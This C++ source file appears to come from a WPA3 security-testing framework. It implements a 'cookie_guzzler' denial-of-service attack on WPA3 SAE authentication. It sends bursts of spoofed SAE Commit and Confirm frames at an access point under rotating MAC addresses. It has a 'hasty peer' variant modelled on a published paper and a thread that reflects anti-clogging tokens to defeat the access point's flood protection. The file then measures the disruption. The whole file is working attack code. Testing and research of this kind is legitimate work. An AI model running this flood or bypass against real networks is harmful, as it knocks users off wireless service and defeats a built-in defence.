#include "attacks/DoS_hard/cookie_guzzler/cookie_guzzler.h"
#include <atomic>
#include <chrono>
#include <memory>
#include <random>
#include <string>
#include <thread>
#include <unistd.h>
#include "attacks/DoS_hard/dos_helpers.h"
#include "attacks/DoS_hard/dos_results.h"
#include "attacks/DoS_soft/bl0ck/bl0ck.h"
#include "attacks/components/sniffer_helper.h"
#include "config/RunStatus.h"
#include "ex_program/external_actors/ExternalConn.h"
#include "interrupt.h"
#include "logger/log.h"
#include "net_parser/radiotap_defs.h"
#include "observer/resource_checker.h"
#include "observer/station_counter.h"
#include "observer/tshark_wrapper.h"
#include "system/firmware/ath9k_htc.h"
#include "system/hw_capabilities.h"
using namespace std;
using namespace chrono;

namespace wpa3_tester::cookie_guzzler {
constexpr int PCAP_SNAPSHOT_LEN = 2000;
constexpr int PCAP_READ_TIMEOUT_MS = 100;
constexpr int PCAP_PROMISC = 1;

class PcapCapture {
	using PcapPtr = unique_ptr<pcap_t, void (*)(pcap_t *)>;
	PcapPtr handle_{ nullptr, [](pcap_t *h) {
						if(h) { pcap_close(h); }
					} };
public:
	PcapCapture(const string &iface, const string &filter) {
		char errbuf[PCAP_ERRBUF_SIZE];
		pcap_t *raw = pcap_open_live(iface.c_str(), PCAP_SNAPSHOT_LEN, PCAP_PROMISC, PCAP_READ_TIMEOUT_MS, errbuf);
		if(!raw) { throw run_err("pcap_open_live failed: {}", string(errbuf)); }
		handle_.reset(raw);
		bpf_program fp{};
		if(pcap_compile(handle_.get(), &fp, filter.c_str(), 1, PCAP_NETMASK_UNKNOWN) != 0) {
			throw run_err("BPF compile failed ({}): {}", filter, string(pcap_geterr(handle_.get())));
		}
		const int set_result = pcap_setfilter(handle_.get(), &fp);
		pcap_freecode(&fp);
		if(set_result != 0) { throw run_err("pcap_setfilter failed: {}", string(pcap_geterr(handle_.get()))); }
		if(pcap_setnonblock(handle_.get(), 1, errbuf) != 0) {
			throw run_err("pcap_setnonblock failed: {}", string(errbuf));
		}
	}

	[[nodiscard]] pcap_t *get() const { return handle_.get(); }
};

void reflect_acm_tokens(const string &iface, const MacAddr &ap_mac, const sae_helper::SAEPair &sae_params,
	const sockaddr_ll &sock_addr, const int fd, atomic<bool> &stop, atomic<uint64_t> &reflected) {
	try {
		// Only AP-originated auth frames; addr2 is the AP transmitter, addr1 is the spoofed STA.
		const PcapCapture capture(iface, "wlan type mgt subtype auth and wlan addr2 " + ap_mac.to_string());
		while(!stop.load() && !g_interrupted) {
			const auto result = components::poll_sniffer<monostate>(
				capture.get(), milliseconds(25), [&](const frame_raw_t &frame) -> optional<monostate> {
					if(stop.load()) { return monostate{}; }
					const auto sae = sae_helper::parse_sae_commit(frame);
					if(!sae || sae->status != sae_defs::STATUS_ANTI_CLOGGING || sae->token.empty()) { return nullopt; }
					const uint16_t radiotap_len = radiotap::get_rt_len(frame);
					if(!radiotap_len || frame.size() < radiotap_len + offsetof(dot11::MgmtHdr, addr1) + MacAddr::len) {
						return nullopt;
					}
					const MacAddr sta_mac(frame.data() + radiotap_len + offsetof(dot11::MgmtHdr, addr1));
					auto params = sae_params;
					params.status = dot11::STATUS_SUCCESS;
					params.token = sae->token;
					const auto commit = sae_helper::make_sae_commit(ap_mac, sta_mac, params);
					const ssize_t sent = sendto(fd,
						commit.data(),
						commit.size(),
						MSG_DONTWAIT,
						reinterpret_cast<const sockaddr *>(&sock_addr),
						sizeof(sock_addr));
					if(sent >= 0) { reflected.fetch_add(1); }
					return nullopt;
				});
			if(holds_alternative<StopReason>(result) && get<StopReason>(result) == StopReason::Interrupted) { break; }
		}
	} catch(const exception &e) { log(LogLevel::ERROR, "ACM bypass token reflector failed: {}", e.what()); }
}

void run_hasty_peer(const int fd, const sockaddr_ll &sock_addr, const int attack_time_sec, const size_t burst_size,
	const size_t frames_per_second_limit, const size_t mac_pool_size, const MacAddr &ap_mac, const string &att_mac,
	const sae_helper::SAEPair &sae_params) {
	// Match paper Listing 4: each burst sends equal counts of Confirm then Commit
	// frames with the same source MAC, and picks a nonzero Confirm token from a
	// small list of random 32-byte values.
	constexpr size_t CONFIRM_TOKEN_COUNT = 20;
	const size_t token_len = sae_defs::group_params.at(sae_defs::P256).scalar_len;
	mt19937 rng(random_device{}());
	uniform_int_distribution<unsigned int> byte_dist(0, 255);
	uniform_int_distribution<size_t> token_dist(0, CONFIRM_TOKEN_COUNT - 1);
	vector confirm_tokens(CONFIRM_TOKEN_COUNT, vector<uint8_t>(token_len));
	for(auto &token: confirm_tokens) {
		for(auto &byte: token) { byte = static_cast<uint8_t>(byte_dist(rng)); }
		if(token[0] == 0) {
			token[0] = 1; // keep token nonzero like paper's captured confirms
		}
	}
	long long counter = 0;
	long long next_log = 0;
	uint64_t burst_index = 0;
	const size_t total_burst_frames = burst_size * 2;
	const auto frame_interval = microseconds(1'000'000 / frames_per_second_limit);
	const auto end_time = steady_clock::now() + seconds(attack_time_sec);
	while(steady_clock::now() < end_time) {
		if(g_interrupted) { throw interrupted_err("cookie_guzzler hasty loop"); }
		const auto burst_start = steady_clock::now();
		// all Commit/Confirm frames in one burst share the same source MAC
		const MacAddr current_mac(firmware::get_rotating_ath_masker_mac(att_mac, mac_pool_size, burst_index++));
		const auto commit = sae_helper::make_sae_commit(ap_mac, current_mac, sae_params);
		const auto confirm = sae_helper::make_sae_confirm(ap_mac, current_mac, confirm_tokens[token_dist(rng)]);
		// Listing 4 sends Confirm burst first, then Commit burst.
		for(size_t i = 0; i < burst_size; ++i) {
			sendto(fd,
				confirm.data(),
				confirm.size(),
				MSG_DONTWAIT,
				reinterpret_cast<const sockaddr *>(&sock_addr),
				sizeof(sock_addr));
			interruptible_sleep(frame_interval);
		}
		for(size_t i = 0; i < burst_size; ++i) {
			sendto(fd,
				commit.data(),
				commit.size(),
				MSG_DONTWAIT,
				reinterpret_cast<const sockaddr *>(&sock_addr),
				sizeof(sock_addr));
			interruptible_sleep(frame_interval);
		}
		const auto target = microseconds(total_burst_frames * 1'000'000 / frames_per_second_limit);
		if(const auto elapsed = steady_clock::now() - burst_start; elapsed < target) {
			this_thread::sleep_for(target - elapsed);
		}
		counter += static_cast<long long>(total_burst_frames);
		if(counter >= next_log) {
			log(LogLevel::DEBUG, "Packets sent: {}", counter);
			next_log += 10 * static_cast<long long>(total_burst_frames);
		}
	}
	log(LogLevel::INFO, "Done. Total packets sent: {}", counter);
}

void run_attack(RunStatus &rs) {
	const ActorPtr ap = rs.get_actor("ap");
	const ActorPtr attacker = rs.get_actor("attacker");
	const auto &att_cfg = rs.config().at("attack_config");
	const string variant = att_cfg.at("variant");
	const bool hasty = variant == "hasty_peer";
	const ActorPtr gc = rs.get_actor("get_commit");
	const optional<sae_helper::SAEPair> sae_params =
		get_commit_values(rs, gc.get(SK::iface), attacker.get(SK::iface), ap.get(SK::ssid), ap.get(SK::mac), 30);
	if(!sae_params.has_value()) { throw run_err("SAE Commit capture failed"); }
	const MacAddr ap_mac = ap.get(SK::mac);
	const string att_mac = attacker.get(SK::mac);
	const size_t burst_size = att_cfg.at("burst_size").get<size_t>();
	const size_t mac_pool_size = att_cfg.contains("mac_pool_size") ? att_cfg.at("mac_pool_size").get<size_t>() : 0;
	const bool acm_bypass = att_cfg.value("acm_bypass", false);
	auto [fd, sock_addr] = bl0ck_attack::get_unblocking_socket(attacker.get(SK::iface));
	log(LogLevel::INFO,
		"SAE Commit captured, variant={}, mac_pool_size={}, acm_bypass={}",
		variant,
		mac_pool_size,
		acm_bypass);
	rs.start_observers();
	interruptible_sleep(seconds(att_cfg.at("sleep_before_sec")));
	rs.process_manager.write_log_all(ATTACK_START_tag);
	// MAC rotates every burst within a fixed pool of mac_pool_size addresses
	const int attack_time_sec = att_cfg.at("attack_time_sec");
	const size_t frames_per_second_limit = att_cfg.at("frames_per_second_limit");
	atomic stop_reflector{ false };
	atomic<uint64_t> reflected_tokens{ 0 };
	thread reflector;
	auto join_reflector = [&] {
		if(reflector.joinable()) {
			stop_reflector.store(true);
			reflector.join();
			if(acm_bypass) {
				log(LogLevel::INFO, "ACM bypass reflected {} anti-clogging token(s)", reflected_tokens.load());
			}
		}
	};
	try {
		if(acm_bypass) {
			log(LogLevel::INFO, "Starting ACM bypass: reflecting status=76 anti-clogging tokens");
			reflector = thread([&] {
				reflect_acm_tokens(attacker.get(SK::iface),
					ap_mac,
					sae_params.value(),
					sock_addr,
					fd,
					stop_reflector,
					reflected_tokens);
			});
		}
		if(hasty) {
			run_hasty_peer(fd,
				sock_addr,
				attack_time_sec,
				burst_size,
				frames_per_second_limit,
				mac_pool_size,
				ap_mac,
				att_mac,
				sae_params.value());
		} else {
			uint64_t burst_index = 0;
			dos_helpers::timed_burst(
				fd,
				sock_addr,
				attack_time_sec,
				burst_size,
				frames_per_second_limit,
				[&]() -> optional<frame_raw_t> {
					const MacAddr current_mac(
						firmware::get_rotating_ath_masker_mac(att_mac, mac_pool_size, burst_index++));
					return optional{ sae_helper::make_sae_commit(ap_mac, current_mac, sae_params.value()) };
				},
				microseconds(1'000'000 / frames_per_second_limit));
		}
	} catch(...) {
		join_reflector();
		close(fd);
		throw;
	}
	join_reflector();
	rs.process_manager.write_log_all(ATTACK_STOP_tag);
	interruptible_sleep(seconds(att_cfg.at("sleep_after_sec")));
	close(fd);
	ap->disconnect();
}

void stats_attack(const RunStatus &rs) {
	vector<unique_ptr<GraphElements>> elements;
	rs.log_events(elements, { DISCONNECT, CONNECT, TESTER_TAGS });
	observer::tshark::tshark_graph(rs, "client", elements, "", "udp.srcport == 1234 && udp.dstport == 5201  ");
	observer::station_counter::create_station_graph(rs, "ap", elements);
	observer::resource_checker::create_graph(rs, rs.get_actor("ap").get(SK::source), elements);
	dos_results::add_ack_fail_stats(rs);
}
}
